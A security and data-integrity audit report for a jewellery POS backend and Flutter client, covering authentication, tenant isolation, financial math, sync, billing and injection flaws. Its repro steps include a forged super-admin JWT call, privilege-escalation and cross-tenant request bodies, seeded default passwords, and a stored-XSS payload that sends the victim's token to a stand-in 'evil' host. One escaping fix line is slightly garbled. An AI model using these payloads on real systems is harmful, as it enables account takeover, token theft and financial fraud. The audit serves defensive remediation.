# Security, Data-Integrity & QA Audit — Assan Jewel / Gold System POS

**Date:** 2026-06-09
**Scope:** `gold_backend` (Node.js/Express 5 + MySQL REST API) and `gold_system` (Flutter desktop offline-first + mobile online-only client)
**Method:** Evidence-based static audit of the actual source. Every finding cites `file:line` and is backed by code that was read; the highest-severity items were independently re-verified by the lead auditor against the source.

---

## 1. Methodology & honest scope statement

This was a **white-box code audit**. The following were fully exercised: backend API authz/authn, multi-tenant isolation, financial/weight calculation correctness, the offline/online sync engine, subscription/billing/feature-gating logic, injection, file uploads, and the public web surface.

**Not performed in this pass (require a running environment — offered as a follow-up):**
- Literal screenshots / click-through of the running mobile & desktop apps.
- Real payment-gateway transactions (there is **no payment gateway** — billing is manual proof-upload + admin approval; see §6).
- Runtime load/stress/performance numbers and DB-under-concurrency benchmarks (the *concurrency defects* are identified statically; the throughput numbers are not).
- Accessibility (WCAG) and usability testing of the Flutter UIs.
- Dynamic API fuzzing against a live instance.

I can run the backend against your local XAMPP MySQL (`gold_db`) and execute the dynamic/CRUD/auth-bypass/concurrency tests with live evidence as a next step.

---

## 2. Severity summary

| Severity | Count |
|---|---|
| **Critical** | 14 |
| **High** | 15 |
| **Medium** | 16 |
| **Low / Info** | 11 |

**The system is NOT production-ready.** It has systemic, cross-cutting defects in three areas that compound each other: (a) **all business-rule enforcement lives in the untrusted client**, (b) **the server trusts client-computed money and stock values**, and (c) **the sync engine lacks the four primitives** (idempotency, tombstones, FK remapping, orchestration) required for correctness. A single weak secret turns several of these into full-platform compromise.

---

## 3. Top 10 must-fix (in order)

1. **Rotate the JWT secret and DB password now** (`SEC-01`) — the signing secret is a 31-char guessable phrase; anyone who guesses it forges a `super-admin` token.
2. **Add authorization to `/api/v1/users`** (`AUTH-02`) — any logged-in *staff* user can currently create owner/admin accounts.
3. **Lock down public registration** (`AUTH-01`) — `role` and `parentId` are mass-assignable by anonymous callers.
4. **Recompute all money/stock server-side** (`FIN-01`) — never persist client totals.
5. **Scope every resource query/write to the tenant + add a stock guard** (`TEN-01`, `FIN-02`).
6. **Mount `checkSubscriptionAccess` (it is dead code) + enforce `hasOnlineBackup` server-side** (`SUB-01`, `SUB-03`).
7. **Re-validate user `status`/role per request; shorten token TTL; add revocation** (`AUTH-03`).
8. **Fix the sync engine**: sales `isSynced=NULL` queue-miss, tombstones for deletes, idempotency keys, local→server FK remapping (`SYNC-01..04`).
9. **Escape JSON-LD before injecting into `<script>`; drop SVG uploads** (`INJ-01`, `INJ-02`).
10. **Add DB constraints** (FKs, `UNIQUE(userId, invoiceNumber)`, `DECIMAL` money columns) and wrap multi-row writes in transactions (`FIN-05`, `FIN-06`).

---

## 4. Detailed findings

### A. Authentication & Authorization

#### SEC-01 — Guessable JWT secret + live secrets in `.env` (CRITICAL)
- **Location:** `gold_backend/.env:2` (`JWT_SECRET`, 31-char human-readable phrase), `.env:5-7` (live DB user/password/name). Used at `authController.js:111,201,287`, `authMiddleware.js:13,35`.
- **Evidence:** `JWT_SECRET` is a short, low-entropy phrase; `jwt.verify()` is called with no `algorithms` pin. `requireSuperAdmin` trusts only `decoded.role` (`authMiddleware.js:36`).
- **Repro / exploit:** `jwt.sign({userId:1,role:"super-admin"}, "<guessed secret>", {expiresIn:"7d"})` → `Authorization: Bearer <forged>` grants the entire `/api/v1/system-*` admin surface; the leaked DB password grants direct MySQL access.
- **Root cause:** Low-entropy secret committed to a tree file; no algorithm pinning; role trusted from token only.
- **Impact:** Full authentication bypass / platform takeover; full DB compromise.
- **Fix:** Rotate both immediately (`crypto.randomBytes(48).toString('hex')` for JWT). Pin `algorithms:['HS256']`. Move secrets to the host secret store. Fail-fast at boot if missing/short. `.env` is git-ignored (good) but treat the current values as burned.

#### AUTH-01 — Public registration allows owner self-provisioning + `role`/`parentId` mass-assignment (CRITICAL)
- **Location:** `routes/auth.js:6` (no auth), `controllers/authController.js:9-70`.
- **Evidence:** `const { ..., parentId, role } = req.body;` then inserted directly. `parentId` is never validated against the caller (the caller is anonymous).
- **Repro:** `POST /api/v1/auth/register {"role":"owner",...}` → live owner tenant + auto free subscription, no payment/approval. Or `{"role":"staff","parentId":<victim_owner_id>}` → grafts an attacker-controlled sub-user **into a victim tenant**.
- **Root cause:** Unauthenticated endpoint accepts privileged fields from the body.
- **Impact:** Mass account creation; cross-tenant account injection; free-tier abuse.
- **Fix:** Public signup forces `role='owner'`, `parentId=null`; ignore client `role`/`parentId`. Create sub-users only through the authenticated, owner-gated `/users` route. Add email verification.

#### AUTH-02 — No authorization on user management → privilege escalation (CRITICAL)
- **Location:** `routes/userRoutes.js:11,14,22` (all `verifyToken` only); `controllers/userController.js:6-76,106-133`.
- **Evidence:** `createUserWithPermissions`/`updateUserWithPermissions` take `role` and `permissions[]` straight from the body with no check that the caller is an owner.
- **Repro:** A `staff` user `POST /api/v1/users {"role":"admin","permissions":[{all true}]}` → mints an admin. The per-module `permissions` table written here is **never read/enforced anywhere**, so it is decorative.
- **Root cause:** Missing `requireOwner` middleware; role/permission accepted from body.
- **Impact:** Lowest-privilege user → full intra-tenant takeover.
- **Fix:** Gate `/users` writes on `req.user.role==='owner' && req.user.parentId==null`; validate `role ∈ {admin,staff}` server-side; actually enforce the permissions table or remove it.

#### AUTH-03 — JWT never revalidated; suspension/deletion/expiry ineffective for 7 days (CRITICAL)
- **Location:** `authMiddleware.js:13-16` (no DB re-check), token TTL `authController.js:202` (`7d`), suspension at `systemOwnersController.js:28`.
- **Evidence:** `verifyToken` trusts the decoded payload and never reloads `users.status`/role. There is no blacklist/token-version.
- **Repro:** User logs in → admin suspends/deletes them or their subscription expires → their existing token keeps working on every endpoint for up to 7 days.
- **Root cause:** Stateless long-lived JWT with no per-request status check and no revocation.
- **Impact:** Cannot disable abusive/non-paying/compromised accounts promptly.
- **Fix:** Re-load `status`/role/`tokenVersion` per request (cache briefly); shorten access-token TTL with refresh tokens; add a revocation/version check.

#### AUTH-04 — Account enumeration + shipped default credentials (MEDIUM)
- **Location:** `authController.js:40,50` (distinct "email already registered" vs "username already taken"); `scripts/seedDatabase.js` seeds `admin@assan-jewel.local / admin123` and `owner@demo.com / password123`.
- **Impact:** Enumeration aids credential stuffing; default super-admin is a backdoor if seeded to prod and not rotated. 6-char password minimum is too weak.
- **Fix:** Generic registration error; force super-admin password reset on first login; never ship defaults to prod; strengthen password policy.

#### AUTH-05 — `GET /auth/admin/session` mounted without `requireSuperAdmin` (LOW/INFO)
- **Location:** `routes/auth.js:12`; handler self-checks `req.user.role` (`authController.js:316`) but nothing populates `req.user` → always 401. Broken no-op, not exploitable. Wire under `requireSuperAdmin`.

---

### B. Multi-Tenant Isolation

#### TEN-01 — Inconsistent tenant scoping (`userId` vs owner) + cross-tenant pull via incremental sync (HIGH)
- **Location:** Resource controllers scope by `req.user.userId` (e.g. `categoryController.js:9`, `itemController.js:10`, `saleController.js:9`); sync/subscription resolve owner via `parentId||id` (`subscriptionController.js:4`, `syncController.js:30`). `fullSync` blocks sub-users (`syncController.js:21`) but **`incrementalSync` does not**.
- **Evidence:** A sub-user's rows (`userId=subUserId`) are invisible to the owner's `GET` list, and vice-versa — the online API and offline sync present **different datasets** for the same tenant. Chained with AUTH-01 (graft a sub-user onto a victim owner), the unguarded incremental sync returns the **victim owner's dataset**.
- **Root cause:** No single source of truth for "tenant id."
- **Impact:** Data fragmentation for legitimate tenants; cross-tenant exfiltration channel.
- **Fix:** Resolve `ownerId = parentId||id` in middleware (`req.ownerId`) and scope **every** resource query by it. Apply the sub-user guard to `incrementalSync`.

#### TEN-02 — Cross-tenant write IDOR in sale create/delete (CRITICAL)
- **Location:** `saleController.js:174-182` (inventory `UPDATE ... WHERE id=?`, no `userId`), `:209-217` (customer credit `UPDATE ... WHERE id=?`, no `userId`), `:57-65` (`getSaleById` child rows fetched by `saleId` only).
- **Evidence (verified):** Referenced `itemId`/`customerId` come from the body and are written without ownership validation.
- **Repro:** `POST /api/v1/sales {items:[{itemId:<victim_item>,quantity:9999}], customerId:<victim_customer>, remainingAmount:99999}` → decrements another tenant's stock and inflates another tenant's customer credit.
- **Root cause:** Foreign IDs trusted from the request; writes not tenant-scoped; no FKs.
- **Impact:** Cross-tenant inventory sabotage and financial tampering.
- **Fix:** Validate every referenced id `WHERE id=? AND userId IN (<tenant>)` inside the transaction; scope all child SELECTs/UPDATEs by tenant.

---

### C. Financial & Data Integrity

#### FIN-01 — Server trusts client-computed money totals on every sale (CRITICAL)
- **Location (verified):** `saleController.js:99-130` — `totalAmount, discount, finalAmount, remainingAmount, paymentStatus` written verbatim from the body; never recomputed from line items.
- **Repro:** `POST /api/v1/sales` with real items but `finalAmount:1` → DB records a 100,000-value sale collected for 1; stock still decrements.
- **Impact:** Every revenue/receivable/profit/tax figure is forgeable and can disagree with its own line items. Same pattern in `exchangeController.js:71-121` (gold-value math) and `oldGoldController.js:80-112` (weight math) — both 100% client-trusted, no recompute, no bounds.
- **Fix:** Recompute totals, balances, gold values, and net/final weights server-side; reject mismatches beyond a rounding epsilon.

#### FIN-02 — Non-atomic stock decrement, no availability guard → overselling & negative stock (CRITICAL)
- **Location (verified):** `saleController.js:174-182` — `UPDATE jewellery_items SET quantity = quantity - ? WHERE id=?` with no `WHERE quantity >= ?`, no `FOR UPDATE`, no `userId`.
- **Repro:** Item qty 1; fire two concurrent sales of qty 1 → quantity becomes -1; both customers "bought" the one piece. Negative `quantity` in the body *increases* stock.
- **Impact:** Oversell, negative on-hand, permanent physical-vs-system divergence.
- **Fix:** `UPDATE ... WHERE id=? AND userId=? AND quantity >= ?`; treat `affectedRows===0` as insufficient stock → roll back.

#### FIN-03 — No duplicate-invoice prevention → double-submit duplicates the sale (CRITICAL)
- **Location:** `saleController.js:114-184`; no `SELECT ... WHERE invoiceNumber` and no unique constraint (no schema, see FIN-05).
- **Repro:** Network retry / double-tap → two `sales` rows, double `sale_items`, **double stock decrement**, double customer credit.
- **Fix:** `UNIQUE(userId, invoiceNumber)` + catch duplicate-key, or a client idempotency token.

#### FIN-04 — Customer `creditBalance` is both auto-incremented and client-overwritable, and not reversed on delete (CRITICAL)
- **Location:** `saleController.js:209` (`creditBalance = creditBalance + ?`) vs `customerController.js:137-151` (`SET ... creditBalance=?` from body, `creditBalance||0`). `deleteSale` (`saleController.js:251-323`) restores inventory but never reverses the credit it added.
- **Repro:** Customer owes 50,000; edit the customer's phone (form posts `creditBalance` as 0/omitted) → balance wiped. Or create then delete a credit sale → dues stay inflated forever.
- **Impact:** Receivables become arbitrary/unrecoverable; no ledger to reconstruct.
- **Fix:** Remove `creditBalance` from the update payload (derive it, or use explicit ledger entries); reverse the increment in `deleteSale` inside the transaction.

#### FIN-05 — No committed schema: no FKs, no unique constraints, unknown money column types (HIGH)
- **Location:** `scripts/migrations/*.sql` only `ALTER`/`CREATE IF NOT EXISTS` peripheral tables. `grep "CREATE TABLE"` matches only `installment_*`, `app_releases`, `blogs`; `grep "FOREIGN KEY|REFERENCES|ON DELETE|UNIQUE"` returns essentially nothing for the financial core.
- **Impact:** `sale_items.saleId`, `payments.saleId`, `sales.customerId`, `subscriptions.planId`, etc. unenforced; orphans possible; money/weight precision unversioned; a fresh deploy cannot reproduce the schema.
- **Fix:** Commit authoritative DDL: `DECIMAL` money/weight, `NOT NULL`, FKs (`ON DELETE RESTRICT` for financial parents), unique keys on invoice/username/email.

#### FIN-06 — Multi-row writes outside sales run without transactions (HIGH)
- **Location:** `userController.js:50-76` (insert user, then loop-insert permissions, bare `pool.query`) and `:128-155` (DELETE-then-reinsert permissions). Only `saleController` uses `beginTransaction` (confirmed).
- **Impact:** Mid-failure leaves users with partial/zero permissions (lockout) or orphaned rows (no FKs to catch them).
- **Fix:** Add a `withTransaction(fn)` helper to `db.js`; wrap every multi-statement write.

#### FIN-07 — Hard deletes of financially-referenced records → orphans / history loss (HIGH)
- **Location:** `itemController.js:265`, `customerController.js:189`, `categoryController.js:173`, `exchangeController.js`, `oldGoldController.js`, `karigarController.js` — unconditional `DELETE`, no dependency check, no FK.
- **Repro:** Sell item 5, then delete item 5 → historical `sale_items` point to a non-existent item; reports join to NULL. Delete a customer with sales → orphaned dues.
- **Fix:** Soft-delete or block on references (the pattern in `systemPlansController.deletePlan:134-148` is correct — replicate it).

#### FIN-08 — Subscription lifecycle not atomic; can yield 0 or 2 Active rows; no proration (HIGH)
- **Location:** `subscriptionController.js:69-88` (upgrade: expire old, then insert new — no transaction), `:100-153` (renew never expires prior), `systemSubscriptionsController.js:65` (approve sets Active without expiring others).
- **Impact:** Owner locked out (0 rows) or double-active (nondeterministic plan selection); paid days lost on upgrade.
- **Fix:** Wrap transitions in a transaction; enforce a single-Active-row invariant; add proration.

#### FIN-09 — `|| 0` coercion + accepted negatives + payment/total inconsistency (MEDIUM ×3)
- **Location:** pervasive — `itemController.js:132-142`, `customerController.js:151`, `expenseController.js:90`, `saleController.js:138`, etc.
- **Evidence:** Missing/NaN numerics silently become 0; no `<0` checks anywhere; `paymentStatus`/`remainingAmount` never reconciled against summed `payments` rows (a "Paid" sale can have zero payment rows).
- **Fix:** Explicit required/type/range/non-negative validation; derive `paymentStatus`/`remainingAmount` from `finalAmount − Σpayments`.

#### FIN-10 — Manual inventory-log writer + unvalidated gold rates (LOW)
- **Location:** `inventoryLogController.js:5-49` (client can POST arbitrary audit logs, desyncing from real stock); `goldRateController.js:38-86` (rates unvalidated, and never used in server-side math). Make logs server-generated; validate rates.

---

### D. Offline / Online Sync (desktop)

> Root cause for this whole class: there is **no sync engine** — just per-record, per-domain, manually-triggered HTTP calls assuming the happy path. The four missing primitives are **idempotency keys, tombstones, FK remapping, and orchestrated push-then-pull**.

#### SYNC-01 — Duplicate creation on retry (no idempotency) (CRITICAL)
- **Location:** `category_provider.dart:186-205` (reference pattern), `sale_provider.dart:376-389`, `inventory_provider.dart:369-380`, `customer_provider.dart:218-237`.
- **Evidence:** Server insert and local `updateServerId`/`updateSyncStatus` are two separate awaits; create payload sends `serverId:null`; server has no idempotency key.
- **Repro:** Create offline → sync → server inserts and returns → crash/connection-loss before `updateServerId` → next sync sees `serverId==null` → **POSTs again → duplicate** (duplicate *financial* records for sales).
- **Fix:** Client-generated UUID idempotency key per row; server upserts on it.

#### SYNC-02 — Delete-while-offline is a silent hard-delete → resurrection on pull (CRITICAL)
- **Location:** `category_provider.dart:139-156` (+ all domains); hard deletes in `local_*_service`. No tombstone/`isDeleted`/queue exists anywhere (grep-confirmed).
- **Repro:** Delete a synced record offline → row gone locally, still on server → reconnect → incremental pull re-inserts it. Deletion permanently lost.
- **Fix:** Soft-delete tombstone (`isDeleted=1, isSynced=0`), push deletes, have the server return deletions in the pull.

#### SYNC-03 — Sales push **local** FK ids (customerId/itemId), no remapping (CRITICAL)
- **Location (verified):** `SaleModel.toJson` emits local `customerId`; `SaleItemModel.toJson` emits local `itemId` (`sale_model.dart:57`, `sale_item_model.dart:57`); `sale_provider.dart:377` posts them; no local→server id remapping exists.
- **Repro:** Create customer+item+sale offline → sync → sale posted with local ids 7/12, which on the server are different/non-existent rows → sale attached to wrong/missing customer & item.
- **Fix:** Resolve referenced ids to their `serverId` (force parents to sync first) before pushing.

#### SYNC-04 — Offline sales saved with `isSynced=NULL` → never enter the unsynced queue (CRITICAL)
- **Location (verified):** `SaleModel` has `this.isSynced` with **no `=0` default** (`sale_model.dart:31`) unlike `CategoryModel`/`JewelleryItemModel` (`=0`); insert writes `isSynced:NULL` (`local_sales_service.dart`); `getUnsyncedSales()` queries `WHERE isSynced = ?` with `0` (`local_sales_service.dart:423`). In SQLite `NULL = 0` is not true.
- **Repro:** Complete a sale offline → row `isSynced=NULL` → tap Sync → `getUnsyncedSales` doesn't match it → sale never reaches the server. Permanent silent financial divergence. (Masked when created while already online.)
- **Fix:** Default `isSynced` to 0; `WHERE isSynced=0 OR isSynced IS NULL`. Apply to `payments`/`sale_items` models too.

#### SYNC-05 — No push-before-pull orchestration; pull clobbers (CRITICAL)
- **Location:** startup pulls only (`splash_screen_desktop.dart:55`, `user_provider.dart:392`); pushes are per-screen manual buttons; `_bulkInsert` matches only by `serverId` (`sync_provider.dart:104-118`).
- **Impact:** Pull on startup can run before any push, duplicating/overwriting; no cross-domain ordering (feeds SYNC-03).
- **Fix:** One orchestrated `syncAll()` = push (dependency-ordered, FK-remapped) then pull, on reconnect and startup.

#### SYNC-06 — Conflict resolution is blind last-write-wins; pull overwrites local edits (HIGH)
- **Location:** `sync_provider.dart:104-125`, `category_provider.dart:240-250` — pull does `update where serverId=?` and forces `isSynced=1`, with no version/timestamp check.
- **Repro:** Edit a record offline (local `isSynced=0`); another device edits it online; reconnect → startup pull overwrites your pending edit **and** flips `isSynced=1` so it never pushes. Edit lost silently.
- **Fix:** During pull, skip/merge rows with `isSynced=0`; compare `updatedAt`; never reset `isSynced` on a row with unpushed changes.

#### SYNC-07 — Inventory decremented twice (local + server) / absolute-value overwrite (HIGH)
- **Location:** `sale_provider.dart:202-224,258-273`; `inventory_provider.updateItem` mirrors the whole row absolute quantity.
- **Impact:** Local sale decrement + mirrored absolute PUT + server sale endpoint are uncoordinated → double decrement or lost decrements across devices.
- **Fix:** One authority for stock math (server, via deltas in the sale transaction); don't also mirror absolute quantity.

#### SYNC-08 — All sync failures swallowed (print, no retry/queue) (HIGH)
- **Location:** pervasive `catch(e){ print(...) }` — `inventory_provider.dart:381`, `sale_provider.dart:244,390`, `sync_provider.dart:48-53`, etc.
- **Impact:** Transient errors become permanent silent divergence; combined with SYNC-01 the retry re-duplicates.
- **Fix:** Durable failure queue with retry/backoff; surface sync status/errors; auto-retry on reconnect.

#### SYNC-09 — Mobile online-only writes lose input on transient failure; null-`serverId` crashes (HIGH)
- **Location:** `sale_provider.dart:248-273`, `customer_provider.dart:158`, `inventory_provider.dart:263`; `remote_sales_service.dart:42-61` calls `jsonDecode` unconditionally (HTML 502 → `FormatException`).
- **Impact:** Flaky-network sales/edits lost and must be re-keyed; some update paths assume non-null `serverId` and crash.
- **Fix:** Buffer/retry mobile writes; preserve input on failure; null-guard `serverId!`; handle non-JSON responses.

#### SYNC-10 — `NetworkHelper.isConnected()` checks connectivity, not reachability (HIGH)
- **Location (verified):** `network_helper.dart:4-7` returns true for any interface (Wi-Fi w/ no internet, captive portal, server down).
- **Impact:** Sync fires when the backend is unreachable → maximizes SYNC-01/08 failure window.
- **Fix:** Lightweight reachability probe (authenticated HEAD/ping) before treating as online.

#### SYNC-11 — Inventory sync bypasses the `_canSync` gate; inconsistent `_canSync` (Bearer null) (MEDIUM ×2)
- **Location:** `inventory_provider.dart:358-385` (sync methods check only `isDesktop`, not `_canSync`); `category_provider.dart:260-265`/`sale_provider.dart:508-513` (no token check) vs `inventory_provider.dart:339-345`/`customer_provider.dart:251-256` (require token).
- **Impact:** Pushes attempted for users without `hasOnlineBackup`; `Authorization: Bearer null` requests → 401s swallowed → permanent unsynced.
- **Fix:** Standardize `_canSync()` = `isOnline && token!=null && hasOnlineBackup` everywhere; gate all sync methods on it.

#### SYNC-12 — Update marked synced even on server rejection; no sale-update path; `replace` footgun (MEDIUM ×3)
- **Location:** `inventory_provider.dart:256-260` (treats non-exception as success though `remote_inventory_service.dart:66` returns `{success:false}` on non-200); no `updateSale` in `sale_provider.dart`; `sync_provider.dart:126-132` uses `ConflictAlgorithm.replace`.
- **Fix:** Check `success`/status before `isSynced=1`; add a sale-update path; never `replace` during pull.

#### SYNC-13 — Local data is global across accounts on a shared device (LOW)
- **Location:** `getUserId()` fetched then ignored in providers (e.g. `category_provider.dart:47`); local services dropped `userId` filters.
- **Impact:** A second account on the same desktop sees the first account's local data.
- **Fix:** Restore `userId` scoping in local queries, or document single-tenant-per-device.

---

### E. Subscription / Billing / Feature Gating

#### SUB-01 — `checkSubscriptionAccess` is dead code → no server-side subscription enforcement (HIGH)
- **Location (verified):** `middleware/subscriptionMiddleware.js` imported by **zero** routes; all write routes use `verifyToken` only.
- **Repro:** With an `Expired`/`Pending` owner JWT, `POST /api/v1/items|sales|customers` → 200 OK. Enforcement is left entirely to the (bypassable) client.
- **Fix:** Mount `checkSubscriptionAccess` on all POST/PUT/DELETE routes (it already resolves the owner correctly).

#### SUB-02 — Plan limits not enforced anywhere; limit columns deliberately dropped (HIGH)
- **Location (verified):** `migrations/2026_05_24_drop_unused_plan_columns.sql` drops `maxProducts/maxCustomers/maxUsers/...` ("Pure decoration"). No `COUNT(*)` checks in any create controller. Flutter `SubscriptionLimitCard` widgets are never instantiated.
- **Impact:** Tiered pricing by capacity is impossible; every plan is effectively unlimited.
- **Fix:** Re-add limit columns and enforce server-side `COUNT(*)` checks in create endpoints if capacity tiers are a product requirement.

#### SUB-03 — `hasOnlineBackup` (premium sync) gated client-side only (HIGH)
- **Location:** `_canSync()` in 12+ providers reads `subscription.hasOnlineBackup`; `syncController.js` never checks the flag; resource POSTs don't either.
- **Repro:** A no-backup tenant calls `GET /api/v1/sync/full` or `POST /api/v1/items` directly → cloud persists their data.
- **Fix:** Enforce `hasOnlineBackup` server-side on sync + cloud-write paths.

#### SUB-04 — Desktop offline bypass: fabricated 30-day "Basic" plan + clock trust (HIGH)
- **Location:** `subscription_provider.dart:254-276` (`_applyBasicPlan` synthesizes an Active 30-day plan when none/expired); expiry via device `DateTime.now()` (`local_subscription_service.dart:81`).
- **Repro:** Disconnect (or roll the OS clock back) → keep full read/write indefinitely; reconnect → data syncs via unprotected endpoints (SUB-01/03).
- **Fix:** Server-side enforcement is the real fix; make `_applyBasicPlan` lock read-only; time-box offline grace.

#### SUB-05 — No payment gateway; status is free-text; admin toggle accepts any value (MEDIUM)
- **Location:** `subscriptionController.js:41-153`, `systemSubscriptionsController.js:40` (`SET status=?` arbitrary string); no `subscriptions` CREATE TABLE / no enum.
- **Note (positive):** Users **cannot** self-activate — upgrade/renew always insert `Pending`, approval is `requireSuperAdmin`. The gap is data-integrity: a fat-fingered status string locks out or wrongly grants a tenant; case-sensitive client checks (`status=="Active"`) break on variants.
- **Fix:** Constrain `status` to an enum/whitelist; long-term integrate a real gateway.

#### SUB-06 — Expiry math inconsistent across layers / off-by-one / timezone-fragile (MEDIUM)
- **Location:** login `endDate >= CURDATE()` (`authController.js:186`, inclusive) vs middleware `now > end` at midnight (`subscriptionMiddleware.js:56`, stricter) vs `/status` 5-day hardcoded grace (`subscriptionController.js:198-223`) vs client `DateTime.now().isAfter` (`subscription_model.dart:110`). `endDate` computed in `+05:00`; client compares device-local.
- **Fix:** One server-authoritative comparison (UTC instant, end-of-day); persisted grace state; never trust client clock.

#### SUB-07 — Downgrade unhandled; renewal/upgrade requests unthrottled (MEDIUM/LOW)
- **Location:** `subscriptionController.js:41-98` (upgrade==downgrade, no usage check); `:125-130` (renew reads `planRows[0]` without checking the plan still exists → 500 on disabled plan); no dedupe/rate-limit.
- **Fix:** Explicit downgrade path with usage-vs-limit checks; reject when a `Pending` request exists; validate plan active on renew.

---

### F. Input Handling / Injection / Uploads / Web

#### INJ-01 — Stored XSS via blog JSON-LD break-out (HIGH)
- **Location (verified):** `publicBlogsRoutes.js:282` `JSON_LD_ARTICLE: JSON.stringify(articleSchema)` injected by plain-regex `applyTokens` into `detail.html:33` `<script type="application/ld+json">{{JSON_LD_ARTICLE}}</script>`. `JSON.stringify` does not escape `<`/`>`/`/`. An unused `jsonText` helper that would have escaped it is imported but not called.
- **Repro:** Create a blog with `title: "x</script><script>fetch('//evil/c?'+localStorage.token)</script>"` → executes for every visitor to the public `/blogs/:slug`. Same via `seoDescription`, `excerpt`, `focusKeyword`, `tags`, `authorName`.
- **Precondition:** Blog creation is `requireSuperAdmin` — but a forged super-admin token (SEC-01) or a malicious/compromised admin makes this a public stored XSS that can steal the JWT from `localStorage`.
- **Fix:** Escape `<`/`>`/`&` to `<`/`>`/`&` before injecting into `<script>` (use the existing `jsonText`); apply to all three JSON-LD tokens.

#### INJ-02 — Stored XSS via SVG blog cover upload served same-origin (HIGH)
- **Location:** `uploadBlogImage.js:26-37` allows `image/svg+xml`; `index.js:53` serves `/uploads` static same-origin; validation is MIME-only (spoofable).
- **Repro:** Upload a `.svg` with `<script>`/`onload`, browse to `/uploads/blogs/<file>.svg` → executes on the trusted domain.
- **Fix:** Drop/sanitize SVG; validate by magic bytes; serve `/uploads` with `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + CSP.

#### INJ-03 — CORS wide open (`Access-Control-Allow-Origin: *`) (HIGH)
- **Location:** `index.js:44` `app.use(cors())`.
- **Impact:** Any origin can read responses and script the API once it has a token; public endpoints openly scrapable.
- **Fix:** Restrict to known app origins; never combine `origin:'*'` with credentials.

#### INJ-04 — No rate limiting on auth/public → brute force + app-layer DoS (HIGH)
- **Location:** no `express-rate-limit`/`helmet` anywhere; `auth/admin/login` unthrottled; `/blogs/:slug` does a `viewCount` UPDATE per hit against a 10-connection pool.
- **Fix:** `express-rate-limit` (strict on auth), `helmet`, lockout/backoff on auth failures.

#### INJ-05 — Item-image upload: no type filter, no size limit, no ownership check (MEDIUM)
- **Location:** `uploadItemImage.js` (no `fileFilter`/`limits`); `itemImageController.js:5-38` never verifies `itemId` belongs to the user.
- **Fix:** Add `limits.fileSize` + image-only magic-byte filter; verify `itemId` ownership.

#### INJ-06 — MIME/extension-only upload validation across all uploaders (MEDIUM)
- **Location:** `uploadBlogImage.js`, `uploadShopLogo.js` (trust `file.mimetype`); `uploadRelease.js` (extension only). Validate by magic bytes.

#### INJ-07 — 20 MB JSON body limit on all routes; verbose error/PII logging (MEDIUM)
- **Location:** `index.js:45` (`limit:"20mb"` on every route incl. unauthenticated); `authController.js:77-101` logs subscription internals; `index.js:176` logs full errors.
- **Fix:** Lower global body limit (~1 MB), raise only on blog routes; structured logging with redaction; logs outside web root.

#### INJ-08 — `.htaccess` infra-path disclosure; release-download path safe-today (LOW)
- **Location:** `.htaccess` committed (server path, hosting account id, Node version); `appReleasesController.js:98` joins DB `filePath` (server-generated today — harden to assert path stays under `uploads/`).

> **Positives verified:** **No SQL injection found** — all queries (including dynamic `IN()` at `syncController.js:36`, dynamic `UPDATE` column set at `appReleasesController.js:253`) use `?` placeholders with hardcoded identifiers. Blog **body** is correctly sanitized with `sanitize-html` after `marked` (`blogRenderer.js:56`). `.env` is git-ignored and not in history.

---

## 5. Cross-cutting root causes

1. **All enforcement is client-side.** Subscriptions, plan limits, online-backup gating, and the (unenforced) permission model are decided in Flutter and bypassable with a direct API call. *Fix at the server.*
2. **The server trusts client-computed money and stock.** Totals, balances, gold values, weights, and stock deltas are persisted as sent. *Recompute server-side.*
3. **No real sync engine.** Missing idempotency, tombstones, FK remapping, and push-then-pull orchestration → divergence whenever the network is imperfect (the normal case for offline-first).
4. **Stateless long-lived JWT + weak secret + no revocation.** Suspension/deletion are ineffective; the secret is guessable.
5. **No DB integrity layer.** No committed schema, FKs, unique constraints, or `DECIMAL` money types; only sales use transactions.
6. **Inconsistent tenant identity** (`userId` vs `parentId||id`) producing both data fragmentation and cross-tenant leakage.

---

## 6. State-enforcement matrix

| State | Server-enforced on writes? | Client-enforced (UI)? | Bypassable? |
|---|---|---|---|
| Subscription **Active** | n/a (allows) | allows | — |
| Subscription **Expired** | **No** (SUB-01) | read-only banner | **Yes** — direct API + desktop offline |
| Subscription **Pending/Rejected** | **No** | read-only | **Yes** |
| Subscription **Grace** (5-day, hardcoded) | **No** (middleware would reject it anyway) | active-ish | **Yes** |
| Client **Basic** (synthesized) | **No** | grants write offline | **Yes** (SUB-04) |
| **User suspended** (`users.status`) | **No** — token ignores status (AUTH-03) | blocks login only | **Yes** — up to 7 days |
| **Plan limits** (items/users/customers) | **No** — columns dropped (SUB-02) | dead widgets | **Yes** (always) |
| **hasOnlineBackup** feature | **No** (SUB-03) | `_canSync()` | **Yes** — direct sync/API |
| **Trial** | — does not exist — | — | — |

**Net:** every gated state is enforced **client-side only** and bypassable with a valid JWT.

---

## 7. Prioritized remediation roadmap

**Phase 0 — emergency (hours):** SEC-01 (rotate secrets, pin alg), AUTH-02 (lock `/users`), AUTH-01 (lock registration), INJ-01 (escape JSON-LD), INJ-02 (drop SVG).

**Phase 1 — server-side enforcement (days):** mount `checkSubscriptionAccess` everywhere + `hasOnlineBackup` (SUB-01/03); unify tenant scoping to `ownerId` + guard incremental sync (TEN-01); per-request status/role check + shorter tokens (AUTH-03); rate-limit + helmet + CORS allowlist (INJ-03/04).

**Phase 2 — financial integrity (1–2 weeks):** recompute all money/stock/weight server-side (FIN-01); atomic stock guard + invoice uniqueness (FIN-02/03); fix `creditBalance` (FIN-04); commit schema with FKs/`DECIMAL`/unique keys (FIN-05); transactions everywhere (FIN-06); soft-delete history (FIN-07); atomic subscription lifecycle (FIN-08); cross-tenant FK validation (TEN-02).

**Phase 3 — sync engine rebuild (2–4 weeks):** idempotency keys (SYNC-01), tombstones (SYNC-02), local→server FK remapping (SYNC-03), `isSynced` NULL fix (SYNC-04), orchestrated push-then-pull with conflict detection (SYNC-05/06), single stock authority (SYNC-07), durable retry queue (SYNC-08), mobile write buffering (SYNC-09), reachability probe (SYNC-10).

**Phase 4 — hardening & polish:** SUB-02/05/06/07, FIN-09/10, INJ-05/06/07/08, SYNC-11/12/13, AUTH-04/05; then dynamic testing, load/perf, and accessibility passes.

---

## 8. What's done right (to preserve)

- Passwords hashed with bcrypt (cost 10); parameterized queries throughout (no SQLi found); admin surface consistently `requireSuperAdmin`-gated; sales create/delete use DB transactions; `systemPlansController.deletePlan` blocks deletes with references (the pattern to replicate); blog markdown body is sanitized; super-admin password change verifies the current password; `.env` is git-ignored and untracked.
